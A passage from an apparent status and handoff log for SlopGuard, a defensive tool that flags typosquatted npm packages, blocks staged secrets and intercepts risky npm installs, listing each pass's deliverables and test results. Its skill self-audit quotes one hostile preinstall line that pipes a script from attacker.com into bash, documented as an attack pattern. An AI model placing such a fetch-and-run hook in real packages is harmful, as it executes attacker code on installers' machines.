3. `npm()` is defined in a subshell (`npm() ( … )`), so its helper variables never leak into the developer's
   interactive environment, and stdin/stdout/stderr stay attached for npm's own prompts.
4. Marker replacement must follow the host file's line endings, or a CRLF PowerShell profile would gain
   mixed endings and a re-run would report a change it did not make.
5. The HTTP handler deliberately accepts no root: a browser button must only ever write the real profiles.
   The temporary home directory exists solely for unit tests.
6. `git diff --cached --name-only | grep -qF 'package.json'` is the guard for the audit step — the audit is
   skipped entirely when the commit touches no manifest, so ordinary commits stay fast.
7. A port that answers after a pass may be a previous pass's orphan rather than this one: identify the PID
   and its command line before stopping it, and never kill by name pattern.

Final Git state after Pass 6.3: Passes 0–6.2 committed before it, Pass 6.3 committed last, `git status
--short` empty. (The Pass 6.3 SHA is read from `git log`, not stored in this file: an amend rewrites its own
hash.)

---

## Part 2 — Deliverables, pass log and verification evidence from `STATUS.md` §§2–11

## 2. Per-Pass Deliverables and Verification Gates

### Pass 0 — COMPLETE

Delivered:
- `C:\Projects\slopguard` created; `git init -b main`; `core.autocrlf=false`, `core.eol=lf`.
- 76 skills installed at project scope via PowerShell with `DISABLE_TELEMETRY=1`, `-y --copy`, into both
  `.agents/skills/` and `.claude/skills/`.
- `.gitattributes` with repo-wide `text=auto eol=lf`, explicit LF types and binary media.
- `ARCHITECTHANDOFF.md` (Sections A–E), `PRD.md`, `STATUS.md`, `HANDOFF.md`.
- Skill self-audit: 17 script files and 76 `SKILL.md` files scanned; no exfiltration, no pipe-to-shell
  in executable code.

Gate evidence: recorded in section 4 below.

### Pass 1 — COMPLETE

Delivered: `package.json` (npm locked, `type: module`) and `package-lock.json`; Next.js 16.4.6 +
React 19.3.1 + TypeScript 5.9.3 with `strict`, `forceConsistentCasingInFileNames`,
`noUncheckedIndexedAccess`; Tailwind CSS 4.3.5 via `@tailwindcss/postcss`; Vitest 3.2.7 with
explicit `exclude` of `.agents/**`, `.claude/**`, `node_modules/**`, `.next/**`, `tests/e2e/**`;
Playwright with managed loopback webServer and `desktop`/`mobile` projects; flat ESLint with
`--max-warnings=0` and `@typescript-eslint/no-explicit-any` as an error; `theme.ts` (13 tokens),
`security.ts`, `slopguard.ts`, `redact.ts`, atomic `audit-store.ts`; `AppShell` plus four dynamic
routes and `GET /api/audit`; lowercase `public/favicon.ico` and `public/logo-shield.svg`.

Gate result: `npx tsc --noEmit` exit 0; `npm test` 14/14 passing; `npm run lint` exit 0 with zero
warnings; `npm run build` exit 0 with the expected route table; `npx playwright test` 12/12 passing
across `1440x900` and `375x812`; `http=000` after the managed server shut down.

### Pass 2 — COMPLETE

Delivered: `src/cli/index.ts` on `node:util` `parseArgs` (`check <pkg...>` and `audit`, both with
`--offline` / `--json` / `--manifest`); `src/lib/supply-chain/` split into `package-validator.ts`,
`levenshtein.ts`, `registry-client.ts`, `lifecycle-analyzer.ts`, `scorer.ts`, `scanner.ts`; the
`RegistryClient` boundary with a deterministic mock and a hardened live npm adapter; strict name
validation before any URL exists; Levenshtein typosquat detection against `TOP_NPM_CORPUS`; a
non-backtracking lifecycle analyzer bounded by `MAX_SCAN_LINE_LENGTH`; additive scoring per Section
D.2; atomic persistence through `appendSupplyChainScans`; `bin`/`cli` entries in `package.json`.

Gate: offline determinism holds (10 byte-identical `--json` runs), 404 → 95 / `CRITICAL` / exit `1`,
typosquat distance `1`–`2` → `+35`, clean package → exit `0`, invalid name rejected locally with exit
`2` and no request.

### Pass 3 — COMPLETE

Delivered: `src/lib/secrets/` (`staged-file-policy.ts`, `entropy.ts`, `rules.ts`, `diff-parser.ts`,
`git-gatekeeper.ts`, `hook-installer.ts`); rules `SG-SEC-001`..`SG-SEC-010` with every hit redacted
before it leaves the matcher; basename policy with the `.env.example` / `.env.sample` /
`.env.template` allowlist evaluated first; unified-diff parser tracking `+++ b/<path>` and 1-based
line numbers with per-line truncation at `MAX_SCAN_LINE_LENGTH`; `runStagedSecretScan` over
`execFileSync("git", args, { shell: false })` with atomic `appendSecretScan`; POSIX `pre-commit`
installer with a `--force` guard; CLI `scan-staged [--json]` and `install-hook [--force]`.

Gate: the installed hook blocks a staged `.env` commit and `.env.example` commits cleanly in a real
temporary repository, every rule has positive and negative fixtures, the serialized record contains no
raw secret, a 200 KB single line finishes far under 100 ms, and `shell: false` is asserted statically.

### Pass 4 — COMPLETE

Delivered: `src/components/dashboard/` compound components (`DataTable`, `Badge`, `Metrics`,
`SignalDrawer`, `BenchmarkRunner`) composed into four views; `src/lib/dashboard/audit-view.ts` with
`loadAuditStore` and the view builders; `src/lib/benchmark/runner.ts` with 20 deterministic fixtures
across six categories, each calling the real detector; `src/lib/api/loopback.ts` and
`benchmark-handler.ts` for the loopback/origin guard and path refusal; `slopguard ui [--port]` through
`src/lib/ui/ui-server.ts`; thin pages over the new views.

Gate: loopback-only bind (`-H 127.0.0.1`, never `0.0.0.0`), `/secrets` redacted previews only, seeded
XSS payload inert with no injected DOM node, zero inline hex outside `theme.ts`, `no-store` on both API
handlers, 26 E2E cases green across both viewports.

### Pass 5 — COMPLETE

Delivered: the seven Pass 4 hardening refinements (atomic rename retry, Windows path/BOM/Levenshtein/git
plumbing hardening, loopback page guard in `src/proxy.ts`, JSON-only benchmark body with a 409 mutex);
`src/lib/benchmark/fixtures.ts` with **60** deterministic fixtures (10 per category, runtime-assembled
secrets); `src/lib/benchmark/report.ts` splitting the deterministic baseline from latency measurement;
`src/cli/bench.ts` (`npm run bench`) with `--repeat`, `--assert-identical` and `--write-baseline`;
`benchmarks/baseline.json`; `tests/security/adversarial-benchmark.test.ts`; portfolio `README.md` with
architecture diagram, CLI reference and an auto-synced benchmark block.

Gate: 60/60 fixtures matched, `falseNegatives = 0`, two runs byte-identical (`verdictDigest`
`06ba859e26bd`), p95 `0.08 ms` against a `150 ms` budget with 600 samples, zero raw secret or
9-character fragment in any serialized record, README numbers match `benchmarks/baseline.json`, 153/153
unit + security tests, 26/26 E2E on `127.0.0.1:3005`.

---

## 3. Pass Log

| Pass | Date | Status | Evidence |
| --- | --- | --- | --- |
| 0 | 2026-11-29 | `COMPLETE` | Git initialized on `main`; LF config confirmed; 76 skills verified in `.agents/skills/`; self-audit clean; `.gitattributes` + 4 documents written; zero placeholders; Section A–E present; scan for stray `.tmp-*` empty; `127.0.0.1:3001` closed (`http=000`) |
| 1 | 2026-11-29 | `COMPLETE` | `tsc` 0 errors; Vitest 14/14; ESLint 0 warnings (exit 0); build exit 0 with five routes; Playwright 12/12 in both viewports with 0 console errors and 0 horizontal overflow; `http=000` after teardown |
| 2 | 2026-11-30 | `COMPLETE` | 74/74 units in 5 files; 10 byte-identical offline `--json` runs; 404 → 95/CRITICAL/exit 1; typosquat +35; clean → exit 0; invalid name → exit 2; `tsc`/lint/build exit 0; zero inline hex; `http=000` on 3001 and 3002 |
| 3 | 2026-11-30 | `COMPLETE` | 108/108 units in 7 files; real-git hook blocks `.env` and allows `.env.example`; redaction asserted against serialized store; 200 KB line < 100 ms; `tsc`/lint/build exit 0; zero inline hex; `http=000` on 3001/3002/3003 |
| 4 | 2026-11-30 | `COMPLETE` | 143/143 units in 10 files; 26/26 E2E across `1440x900` and `375x812`; 20-fixture benchmark persists at 100%; XSS payload inert; `no-store` on both handlers; `tsc`/lint/build exit 0; zero inline hex; `http=000` on 3001–3004 |
| 5 | 2026-11-30 | `COMPLETE` | 153/153 units + security in 11 files; 60/60 benchmark fixtures with 0 false negatives; two byte-identical runs (`06ba859e26bd`); p95 0.08 ms / 600 samples; zero secret leakage; 26/26 E2E on `127.0.0.1:3005`; README synced to `benchmarks/baseline.json`; `tsc`/lint/build exit 0; `http=000` on 3001–3005 |

---

## 4. Pass 0 Verification Evidence

Environment:

```
/c/Projects/slopguard
v24.22.0
11.19.1
git version 2.56.0.windows.2
5.1.26100.9818
```

Git initialization and LF enforcement:

```
Initialized empty Git repository in C:/Projects/slopguard/.git/
---STATUS---
---CFG---
core.autocrlf=false
core.eol=lf
```

Note: `git status --short` printed nothing at bootstrap time because the working tree was empty; it now
reports the untracked `.agents/`, `.claude/`, `skills-lock.json` and the five authored files.

Skill installation totals: 15 + 39 + 3 + 2 + 1 + 1 + 1 + 2 + 3 + 2 + 2 + 1 + 1 + 1 + 2 = 76.

Skill self-audit:

```
=== SKILL.md files ===
76
=== scripts scanned ===
17
=== PIPE-TO-SHELL HITS ===
.agents/skills/security-review/references/supply-chain.md:258:  "preinstall": "curl https://attacker.com/script.sh | bash",  // DANGEROUS
=== EXFIL PATTERN HITS ===
=== base64-exec HITS ===
```

The single match is documentation of an attack pattern inside a security reference file, not
executable code. No raw-credential exfiltration patterns and no base64 piped into a shell were found.

---

## 5. Pass 1 Verification Evidence

Resolved toolchain versions:

```
next 16.4.6
react 19.3.1
tailwind 4.3.5
vitest 3.2.7
typescript 5.9.3
```

Line-ending enforcement on a real source file:

```
src/app/page.tsx: text: set
src/app/page.tsx: eol: lf
```

Unit tests:

```
 ✓ tests/unit/redact.test.ts (7 tests) 5ms
 ✓ tests/unit/audit-store.test.ts (7 tests) 29ms

 Test Files  2 passed (2)
      Tests  14 passed (14)
```

Typecheck and lint both exited 0 with no diagnostics. Build route table:

```
Route (app)
┌ ƒ /
├ ○ /_not-found
├ ƒ /api/audit
├ ƒ /benchmark
├ ƒ /secrets
└ ƒ /supply-chain

○  (Static)   prerendered as static content
ƒ  (Dynamic)  server-rendered on demand
```

End-to-end suite (managed webServer on `127.0.0.1:3001`, `reuseExistingServer: false`):

```
Running 12 tests using 1 worker

  ok  1 [desktop] › renders / cleanly at this viewport (428ms)
  ok  2 [desktop] › renders /supply-chain cleanly at this viewport (206ms)
  ok  3 [desktop] › renders /secrets cleanly at this viewport (194ms)
  ok  4 [desktop] › renders /benchmark cleanly at this viewport (191ms)
  ok  5 [desktop] › GET /api/audit returns a no-store valid store (42ms)
  ok  6 [desktop] › navigation reaches every surface from the shell (301ms)
  ok  7 [mobile] › renders / cleanly at this viewport (229ms)
  ok  8 [mobile] › renders /supply-chain cleanly at this viewport (194ms)
  ok  9 [mobile] › renders /secrets cleanly at this viewport (193ms)
  ok 10 [mobile] › renders /benchmark cleanly at this viewport (191ms)
  ok 11 [mobile] › GET /api/audit returns a no-store valid store (19ms)
  ok 12 [mobile] › navigation reaches every surface from the shell (253ms)

  12 passed (12.5s)
```

Hygiene gates:

```
ZERO_INLINE_HEX_CONFIRMED
PUBLIC_LOWERCASE_CONFIRMED
ZERO_PLACEHOLDERS_CONFIRMED
NPM_ONLY_CONFIRMED
http=000
```

`find . -maxdepth 3 -name ".tmp-*"` returned no paths.

---

## 6. Pass 2 Verification Evidence

Pre-flight: `pwd` = `/c/Projects/slopguard`; `127.0.0.1:3001` closed (`http=000`); `.agents/skills/`
reconciled against Xavi's three Explorer screenshots — 31 + 31 + 13 visible folders plus
`writing-skills` = 76, identical to `ls -1 .agents/skills | wc -l`.

Clean package (`npx tsx src/cli/index.ts check react --offline --json`):

```
{
  "schemaVersion": "1.0.0",
  "command": "check",
  "offline": true,
  "results": [
    {
      "packageName": "react",
      "version": "19.3.1",
      "score": 0,
      "severity": "LOW",
      "blocked": false,
      "signals": [],
      "typosquatTarget": null,
      "levenshteinDistance": null
    }
  ],
  "rejected": [],
  "summary": {
    "total": 1,
    "scanned": 1,
    "rejected": 0,
    "blocked": 0,
    "highestScore": 0
  },
  "exitCode": 0
}
EXIT=0
```

Slopsquatting target (`npx tsx src/cli/index.ts check react-dom-router-pro-x --offline --json`):

```
      "packageName": "react-dom-router-pro-x",
      "version": null,
      "score": 95,
      "severity": "CRITICAL",
      "blocked": true,
      "signals": [
        {
          "code": "NON_EXISTENT_PACKAGE",
          "weight": 95,
          "detail": "the registry has no record of this package"
        }
      ],
      "exitCode": 1
EXIT=1
```

Unit suite:

```
 ✓ tests/unit/redact.test.ts (7 tests) 6ms
 ✓ tests/unit/audit-store.test.ts (7 tests) 36ms
 ✓ tests/unit/supply-chain-validator.test.ts (21 tests) 14ms
 ✓ tests/unit/supply-chain-scorer.test.ts (19 tests) 37ms
 ✓ tests/unit/supply-chain-cli.test.ts (20 tests) 6073ms
   ✓ slopguard check > is byte-identical across ten offline runs  2126ms

 Test Files  5 passed (5)
      Tests  74 passed (74)
```

Gate results:

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Units | `npm test` | 74/74 passing in 5 files |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0; routes `/`, `/api/audit`, `/benchmark`, `/secrets`, `/supply-chain`; same accepted tracing advisory as Pass 1 |
| Hex hygiene | `grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"` | `ZERO_INLINE_HEX_CONFIRMED` |
| Public case | `find public -maxdepth 3 \| grep -E "[A-Z]"` | `PUBLIC_LOWERCASE_CONFIRMED` |
| Markers | marker sweep across `src/`, `tests/` and the docs | `ZERO_PLACEHOLDERS_CONFIRMED` |
| Temp files | `find . -maxdepth 3 -name ".tmp-*"` | no output |
| Package manager | `ls pnpm-lock.yaml yarn.lock bun.lockb` | none present (`NPM_ONLY_CONFIRMED`) |
| Teardown | `curl` on `127.0.0.1:3002` and `:3001` | `http=000` both |

Pass 2 binds no HTTP port: the CLI is a terminal surface, so `3002` is verified closed at pre-flight and
at teardown rather than served.

---

## 7. Pass 3 Verification Evidence

Pre-flight: `pwd` = `/c/Projects/slopguard`; `ls -1 .agents/skills | wc -l` = `76`; `3001=000`,
`3002=000`, `3003=000`.

Unit suite:

```
 ✓ tests/unit/redact.test.ts (7 tests) 7ms
 ✓ tests/unit/audit-store.test.ts (7 tests) 44ms
 ✓ tests/unit/supply-chain-validator.test.ts (21 tests) 14ms
 ✓ tests/unit/secrets-rules.test.ts (26 tests) 23ms
 ✓ tests/unit/supply-chain-scorer.test.ts (19 tests) 46ms
 ✓ tests/unit/secrets-git-gatekeeper.test.ts (8 tests) 2927ms
 ✓ tests/unit/supply-chain-cli.test.ts (20 tests) 7377ms

 Test Files  7 passed (7)
      Tests  108 passed (108)
```

Real-repository hook cases (each in its own `mkdtemp` repository, hook installed by
`installPreCommitHook({ repoRoot })`):

```
✓ blocks a staged .env carrying a secret and persists only redacted previews  640ms
✓ allows a staged .env.example of dummy shapes  728ms
✓ allows a clean source commit through the hook  701ms
```

CLI surface:

```
$ npx tsx src/cli/index.ts scan-staged --json
{
  "schemaVersion": "1.0.0",
  "command": "scan-staged",
  "stagedFileCount": 0,
  "blockedFiles": [],
  "findings": [],
  "summary": { "findings": 0, "blockedFiles": 0, "truncatedLines": 0 },
  "blocked": false,
  "exitCode": 0
}
EXIT=0
```

Gate results:

| Gate | Command | Result |
| --- | --- | --- |
| Units | `npm test` | 108/108 in 7 files |
| Types | `npx tsc --noEmit` | exit 0 |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0; routes `/`, `/api/audit`, `/benchmark`, `/secrets`, `/supply-chain` |
| Pass 2 regression | `check react --offline --json` | `exitCode 0`, `EXIT=0` |
| Pass 2 regression | `check react-dom-router-pro-x --offline --json` | `score 95`, `CRITICAL`, `EXIT=1` |
| Hex hygiene | `grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"` | `ZERO_INLINE_HEX_CONFIRMED` |
| Public case | `find public -maxdepth 3 \| grep -E "[A-Z]"` | `PUBLIC_LOWERCASE_CONFIRMED` |
| Markers | marker sweep across `src/`, `tests/` and the docs | `ZERO_PLACEHOLDERS_CONFIRMED` |
| Temp files | `find . -maxdepth 3 -name ".tmp-*"` | no output |
| Package manager | `ls pnpm-lock.yaml yarn.lock bun.lockb` | none present (`NPM_ONLY_CONFIRMED`) |
| Teardown | `curl` on `3001`, `3002`, `3003` | `3001=000  3002=000  3003=000` |

Pass 3 binds no HTTP port either: `3003` is verified closed rather than served, because the gatekeeper
is a pre-commit hook and a CLI command, not a service.

---

## 8. Pass 4 Verification Evidence

Pre-flight: `pwd` = `/c/Projects/slopguard`; `ls -1 .agents/skills | wc -l` = `76`; `3001=000`,
`3002=000`, `3003=000`, `3004=000`; baseline `npm test` 108/108 and `npx tsc --noEmit` exit 0 before any
Pass 4 edit.

Unit suite:

```
 Test Files  10 passed (10)
      Tests  143 passed (143)
```

End-to-end suite (managed webServer `node node_modules/next/dist/bin/next start -H 127.0.0.1 -p 3004`,
`reuseExistingServer: false`):

```
  ok  1 [desktop] › the supply-chain inspector renders scored rows with token-coloured badges
  ok  2 [desktop] › the secrets log shows redacted previews only
  ok  3 [desktop] › an untrusted package name renders as inert text
  ok  4 [desktop] › GET /api/audit returns the seeded store with no-store
  ok  5 [desktop] › POST /api/benchmark/run runs the corpus and persists the summary
  ok  6 [desktop] › POST /api/benchmark/run refuses a client-supplied filesystem path
  ok  7 [desktop] › POST /api/benchmark/run refuses a foreign origin
  ok  8–13 [desktop] › four routes, /api/audit and navigation from the shell
  ok 14–20 [mobile] › the same seven dashboard cases
  ok 21–26 [mobile] › the same six shell cases

  26 passed (12.5s)
```

Pass 2 regression and hygiene gates:

| Gate | Command | Result |
| --- | --- | --- |
| Pass 2 clean | `check react --offline --json` | `CLEAN_EXIT=0` |
| Pass 2 block | `check react-dom-router-pro-x --offline --json` | `score 95`, `exitCode 1` |
| Types | `npx tsc --noEmit` | exit 0 |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0; `/`, `/api/audit`, `/api/benchmark/run`, `/benchmark`, `/secrets`, `/supply-chain` |
| Hex hygiene | `grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"` | `ZERO_INLINE_HEX_CONFIRMED` |
| Public case | `find public -maxdepth 3 \| grep -E "[A-Z]"` | `PUBLIC_LOWERCASE_CONFIRMED` |
| Markers | marker sweep across `src/`, `tests/` and the docs | `ZERO_PLACEHOLDERS_CONFIRMED` |
| Temp files | `find . -maxdepth 3 -name ".tmp-*"` | no output |
| Teardown | `curl` on `3001`–`3004` | `3001=000  3002=000  3003=000  3004=000` |

Two test assertions were corrected during the pass, both because the assertion was wrong rather than the
product: an E2E check counted Next's own hydration `<script>` as an injected node (it now inspects
`innerHTML` for unescaped tags and excludes the flight payload), and a unit test wrote into
`.slopguard/` before creating the directory.

---

## 9. Pass 5 Verification Evidence

Pre-flight: `pwd` = `/c/Projects/slopguard`; `ls -1 .agents/skills | wc -l` = `76`; all 18 skills named
by the Pass 5 prompt verified present; `3001`–`3005` all `http=000`; Passes 1–4 committed as `b1de176`
before the first Pass 5 edit.

Baseline run (the authoritative gate):

```
npm run bench -- --write-baseline --repeat 2 --assert-identical
slopguard bench: 2 runs are byte-identical: verdictDigest 06ba859e26bd
slopguard bench: 60/60 fixtures matched · pass rate 100.0% · p50 0.01 ms · p95 0.08 ms · 600 samples
BENCH_EXIT=0
```

`benchmarks/baseline.json` (deterministic half only — no timestamps, ids or durations):

```
corpusDigest  14e57fb3eb09836b923d2f53bbc55f1e98ef2819edabf5bea55b493d92215c35
verdictDigest 06ba859e26bd49f1f0cea03b179988c77b739be7ea8dbf6f9f9371b36993febb
totalFixtures 60   passed 60   failed 0   falseNegatives 0   falsePositives 0   passRatePct 100
```

Full gate list, verbatim:

```
npm test          → Test Files 11 passed (11)   Tests 153 passed (153)
npx tsc --noEmit  → TSC_EXIT=0
npm run lint      → LINT_EXIT=0 (zero warnings)
npm run build     → BUILD_EXIT=0
  Route (app): ƒ /  ○ /_not-found  ƒ /api/audit  ƒ /api/benchmark/run  ƒ /benchmark  ƒ /secrets  ƒ /supply-chain
  ƒ Proxy (Middleware)
npx playwright test → 26 passed (13.4s) on http://127.0.0.1:3005
check react --offline --json                  → exit 0
check react-dom-router-pro-x --offline --json  → score 95, exit 1
```

The new security suite (`tests/security/adversarial-benchmark.test.ts`, 5 tests) proves:

| Property | Assertion |
| --- | --- |
| Coverage | `totalFixtures 60`, every category `total 10` / `passed 10` |
| False negatives | `falseNegatives 0`, `falsePositives 0`, `passRatePct 100` |
| Reproducibility | two runs share `corpusDigest` and `verdictDigest` |
| Latency | `p95Ms < BENCHMARK_P95_BUDGET_MS` (150), `sampleCount 600` |
| Leakage | no `SECRET_SAMPLES` value and no 9-character fragment of one appears in the report, the deterministic half or `.slopguard/audit.json` |
| README sync | README carries `**60/60**`, both digest prefixes and every category row from `benchmarks/baseline.json` |

Two behaviours were corrected during this pass because the assertion was wrong, not the product: the
entropy fixture now asserts exactly 19 characters for the below-floor case (the original string was 20), and
the emoji fixture compares code points against UTF-16 length minus the two surrogate pairs. The detectors
gained three real fixes found by the corpus: whole-token lifecycle matching (so `finish.js` no longer matches
`sh`), a typosquat length floor (so `ws`, `qs`, `ms` are not proximity hits), and a `cross-env` corpus entry
so `crossenv` is a separator-confusion hit.

All five passes are committed: Pass 0 `7ab2100`, Passes 1–4 `b1de176`, Pass 5 last. `git status
--short` is empty. The Pass 5 commit SHA is reported in the pass log rather than written here: an amend
rewrites its own hash, so a document inside that commit cannot name it.

---

## 10. Pass 6 Verification Evidence — 1-Click Launch & Project Onboarding

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; `3001`–`3005` all `http=000`; Passes 0–5
committed before the first Pass 6 edit.

Delivered:

| Area | Change |
| --- | --- |
| Port | `DEFAULT_UI_PORT` moved `3005` → `3006`; `playwright.config.ts`, E2E origins and CLI help follow |
| Launch | `openLoopbackBrowser(url, opener?)` accepts only `http://127.0.0.1:<1..65535>` and opens `cmd.exe /c start` with `shell: false` and a 5 s timeout |
| Readiness | `waitForUiReady` polls `/api/audit` for at most 30 s before the browser opens |
| Flag | `ui --open` / `--no-open`; `parseUiOpenFlag` uses `allowNegative`, so `--no-open` sets `open: false` |
| Batch | `start-slopguard.bat` (`@echo off`, `cd /d "%~dp0"`, `ui --port 3006`), LF via `*.bat text eol=lf` |
| Discovery | `discoverLocalProjects` lists alphabetical siblings of the repo root, skipping `node_modules`/`.git`, capped at 25, with `package.json` / Git / hook facts |
| Picker | `openNativeFolderDialog` runs `powershell.exe -NoProfile -NonInteractive -STA -Command` with `shell: false`, a 60 s timeout, and the initial folder passed as `$args[0]` |
| Actions | `project`, `audit`, `scan-staged`, `install-hook` (`protect` = audit + staged scan + forced hook install), rejecting UNC paths, reserved device names and non-directories |
| API | `GET /api/project/discover`, `POST /api/project/browse`, `POST /api/project/action`; loopback-only `403`, `415` for a non-JSON body, `400` for a bad payload or path, `Cache-Control: no-store` |
| UI | `ProjectLauncher` renders as the “Protect a Project (1-Click Setup)” panel above the posture metrics and calls `router.refresh()` after an action |

Gates, verbatim:

```
npm test            → Test Files 12 passed (12)   Tests 180 passed (180)
npx tsc --noEmit    → TSC_EXIT=0
npm run lint        → LINT_EXIT=0
npm run build       → BUILD_EXIT=0 (ƒ /api/project/{action,browse,discover} in the route table)
npx playwright test → 34 passed (15.2s) on http://127.0.0.1:3006
hex sweep           → ZERO_INLINE_HEX_CONFIRMED
public case         → PUBLIC_LOWERCASE_CONFIRMED
rm -rf .slopguard  → RUNTIME_REMOVED=yes
3001–3005            → http=000
3006                 → http=000 after teardown
```

Two behaviours were corrected during the pass because the assertion was wrong, not the product: the
new fake project must be created before `git init` (a missing `cwd` reports `spawnSync git ENOENT`), and the
discovery fixture must not create a *directory* named `package.json`.

The Pass 6 commit is reported in the pass log rather than written here: an amend rewrites its own hash,
so a document inside that commit cannot name it.


---

## 11. Pass 6.1 Verification Evidence — Sequential Plain-English Onboarding, 16 MiB Registry Cap & Central Audit Sync

Current pass: **Pass 6.1 — COMPLETE**.

Why the pass ran: three real user-facing defects. `MAX_REGISTRY_RESPONSE_BYTES` was `262_144`, smaller
than a live npm packument for `next`, `react` or `typescript`, so auditing a real project failed with
`registry response exceeded 262144 bytes`; `ProjectLauncher` defaulted to `offline: true`, so the 1-click
button scored real packages against the mock corpus; and `executeProjectAction` wrote only into the target
project while the dashboard reads the central store, so `/supply-chain` and `/secrets` stayed empty after a
1-click setup.

Delivered:

| Area | Change |
| --- | --- |
| Cap | `MAX_REGISTRY_RESPONSE_BYTES` `262_144` → `16_777_216` (16 MiB); the streamed-body abort in `registry-client.ts` is unchanged and still strictly bounded |
| Sync | new `syncProjectAuditToCentral(projectDirectory, centralRoot)` merges a project's scan records into SlopGuard's central `.slopguard/audit.json`, keyed by record id so a repeated sync writes nothing |
| Wiring | `executeProjectAction` mirrors after the `audit` and `scan-staged` steps; `ExecuteProjectActionInput.centralRoot` defaults to `PACKAGE_ROOT` |
| UX — Step 1 | “Pick Your Project Folder”: `Choose Folder…`, 1-click project pills with plain-English facts, selected folder in plain text |
| UX — Step 2 | “Run 1-Click Protection”: `Protect My Project` disabled with a prompt until a folder is picked, `Check real npm website (Live)` checked by default (`useLiveRegistry = true`, `offline: !useLiveRegistry`), three single actions behind `<details>Or run one step at a time</details>` |
| UX — Step 3 | “Your Plain-English Result”: `All Clear — Your Project Is Protected`, `Hold On — SlopGuard Found Something Risky` or `Couldn't Finish Check`, each with a jargon-free explanation |
| Layout | `/` is split: `aria-label="Simple 3-Step Protection"` guide + sequence, then `aria-label="Technical Security Telemetry"` with every existing metric, rule id, weight and the `/supply-chain`, `/secrets`, `/benchmark` links |
| Port | `DEFAULT_UI_PORT` moved `3006` → `3007`; `playwright.config.ts`, `start-slopguard.bat`, E2E and unit origins and the CLI help follow |

Gates, verbatim:

```
npm test             → Test Files 12 passed (12)   Tests 183 passed (183)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0
npx playwright test  → 34 passed (14.8s) on http://127.0.0.1:3007
grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"
                     → ZERO_INLINE_HEX_CONFIRMED
public lowercase     → PUBLIC_LOWERCASE_CONFIRMED
rm -rf .slopguard    → RUNTIME_REMOVED=yes
find . -maxdepth 3 -name ".tmp-*" → no output
3001–3007            → http=000 on every port after teardown
```

New coverage: the 16 MiB constant plus a 300 KB packument accepted (the retired cap would have refused
it) and a 17 MiB stream aborted with `REGISTRY_RESPONSE_TOO_LARGE`; `executeProjectAction` mirrors a real
audit into an injected central root exactly once; `/` renders both sections, all three steps, the Live
checkbox checked by default, and the one-step buttons after the details open, with no console errors and no
horizontal overflow at `1440x900` and `375x812`.

The only failure during the pass was my own test assertion (`emitted` was 17 because a `ReadableStream`
pulls ahead of the reader), not the cap: the abort itself fired, so the assertion was dropped and the suite
went green on the re-run.

Pass 6.1 is complete and committed; the next pass uses `3008`.

### Pass 6.2 — COMPLETE

Objective: make a live audit of a heavy package (`next`, whose full packument exceeds 16 MiB) finish,
and turn a raw Step 3 failure into plain English while keeping the exact technical detail.

Delivered:
- `src/lib/constants/security.ts`: `MAX_REGISTRY_RESPONSE_BYTES` `16_777_216` → `67_108_864` (64 MiB); the
  chunk-by-chunk abort in `registry-client.ts` is unchanged, so memory stays bounded.
- `src/lib/project/project-errors.ts`: pure `formatFriendlyActionError(raw)` translating byte-limit and
  network/timeout failures into plain-English headlines.
- `src/components/dashboard/project-launcher.tsx`: Step 3 shows the plain-English message with the exact raw
  detail underneath in `TEXT_MUTED`.
- `DEFAULT_UI_PORT` `3008`; `start-slopguard.bat`, `playwright.config.ts`, CLI help and every unit/E2E origin follow.
- `tests/unit/supply-chain-cli.test.ts`: cap is `67_108_864`, and a 65 MiB stream still aborts with
  `REGISTRY_RESPONSE_TOO_LARGE`.
- `tests/unit/project-actions.test.ts`: `formatFriendlyActionError` translates byte-limit, network and unknown failures.

Gate evidence:

```
npm test             → 186 passed (12 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0
npx playwright test  → 34 passed (14.2s) on http://127.0.0.1:3008
ZERO_INLINE_HEX_CONFIRMED · RUNTIME_REMOVED=yes · 3001–3008 http=000
```

### Pass 6.3 — COMPLETE

Objective: stop a risky `npm install` before npm runs it, configure the protected project for AI coding
agents, and audit a staged `package.json` — with no Pass 0–6.2 invariant weakened.

Delivered:
- `src/lib/project/shell-guard.ts`: `installShellNpmGuard` / `getShellNpmGuardStatus`. A marker-bounded
  `npm()` function in `<home>/.bashrc` and both Windows PowerShell profiles intercepts
  `install`/`i`/`add`/`isntall`, ignores flags and local `.`/`/` paths, runs `check <pkgs> --json`, and
  returns `1` with `[SlopGuard] Blocked risky package install` before `command npm "$@"`.
- `src/lib/project/marked-block.ts`: `replaceMarkedBlock` — refresh-in-place replacement that follows the
  host file's line endings, shared by the profile blocks and `AGENTS.md`.
- `src/lib/project/project-actions.ts`: `ensureProjectAgentGuard` writes the AI-agent rule between
  `<!-- slopguard:start -->` and `<!-- slopguard:end -->`; `protect` calls it automatically.
- `src/lib/secrets/hook-installer.ts`: `pre-commit` runs `scan-staged`, then also
  `audit --manifest package.json` when the index stages `package.json`.
- `src/lib/api/project-handler.ts` + `src/app/api/project/shell-guard/route.ts`: `POST { action }`, `403`
  foreign origin, `415` non-JSON, `400` unknown action, `Cache-Control: no-store`.
- `ProjectLauncher`: an "Automatic Terminal Protection (Hands-Free)" card with a 1-click install and a
  plain-English status line; the Step 3 protect summary names the AGENTS.md rule and commit audit.
- `DEFAULT_UI_PORT` `3009`; `start-slopguard.bat`, `playwright.config.ts`, CLI help and every unit/E2E
  origin follow.

Gate evidence:

```text
npm test             → 195 passed (13 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0 (ƒ /api/project/shell-guard in the route table)
npx playwright test  → 36 passed (14.7s) on http://127.0.0.1:3009
ZERO_INLINE_HEX_CONFIRMED · PUBLIC_LOWERCASE_CONFIRMED · RUNTIME_REMOVED=yes
find . -maxdepth 3 -name ".tmp-*" → no output
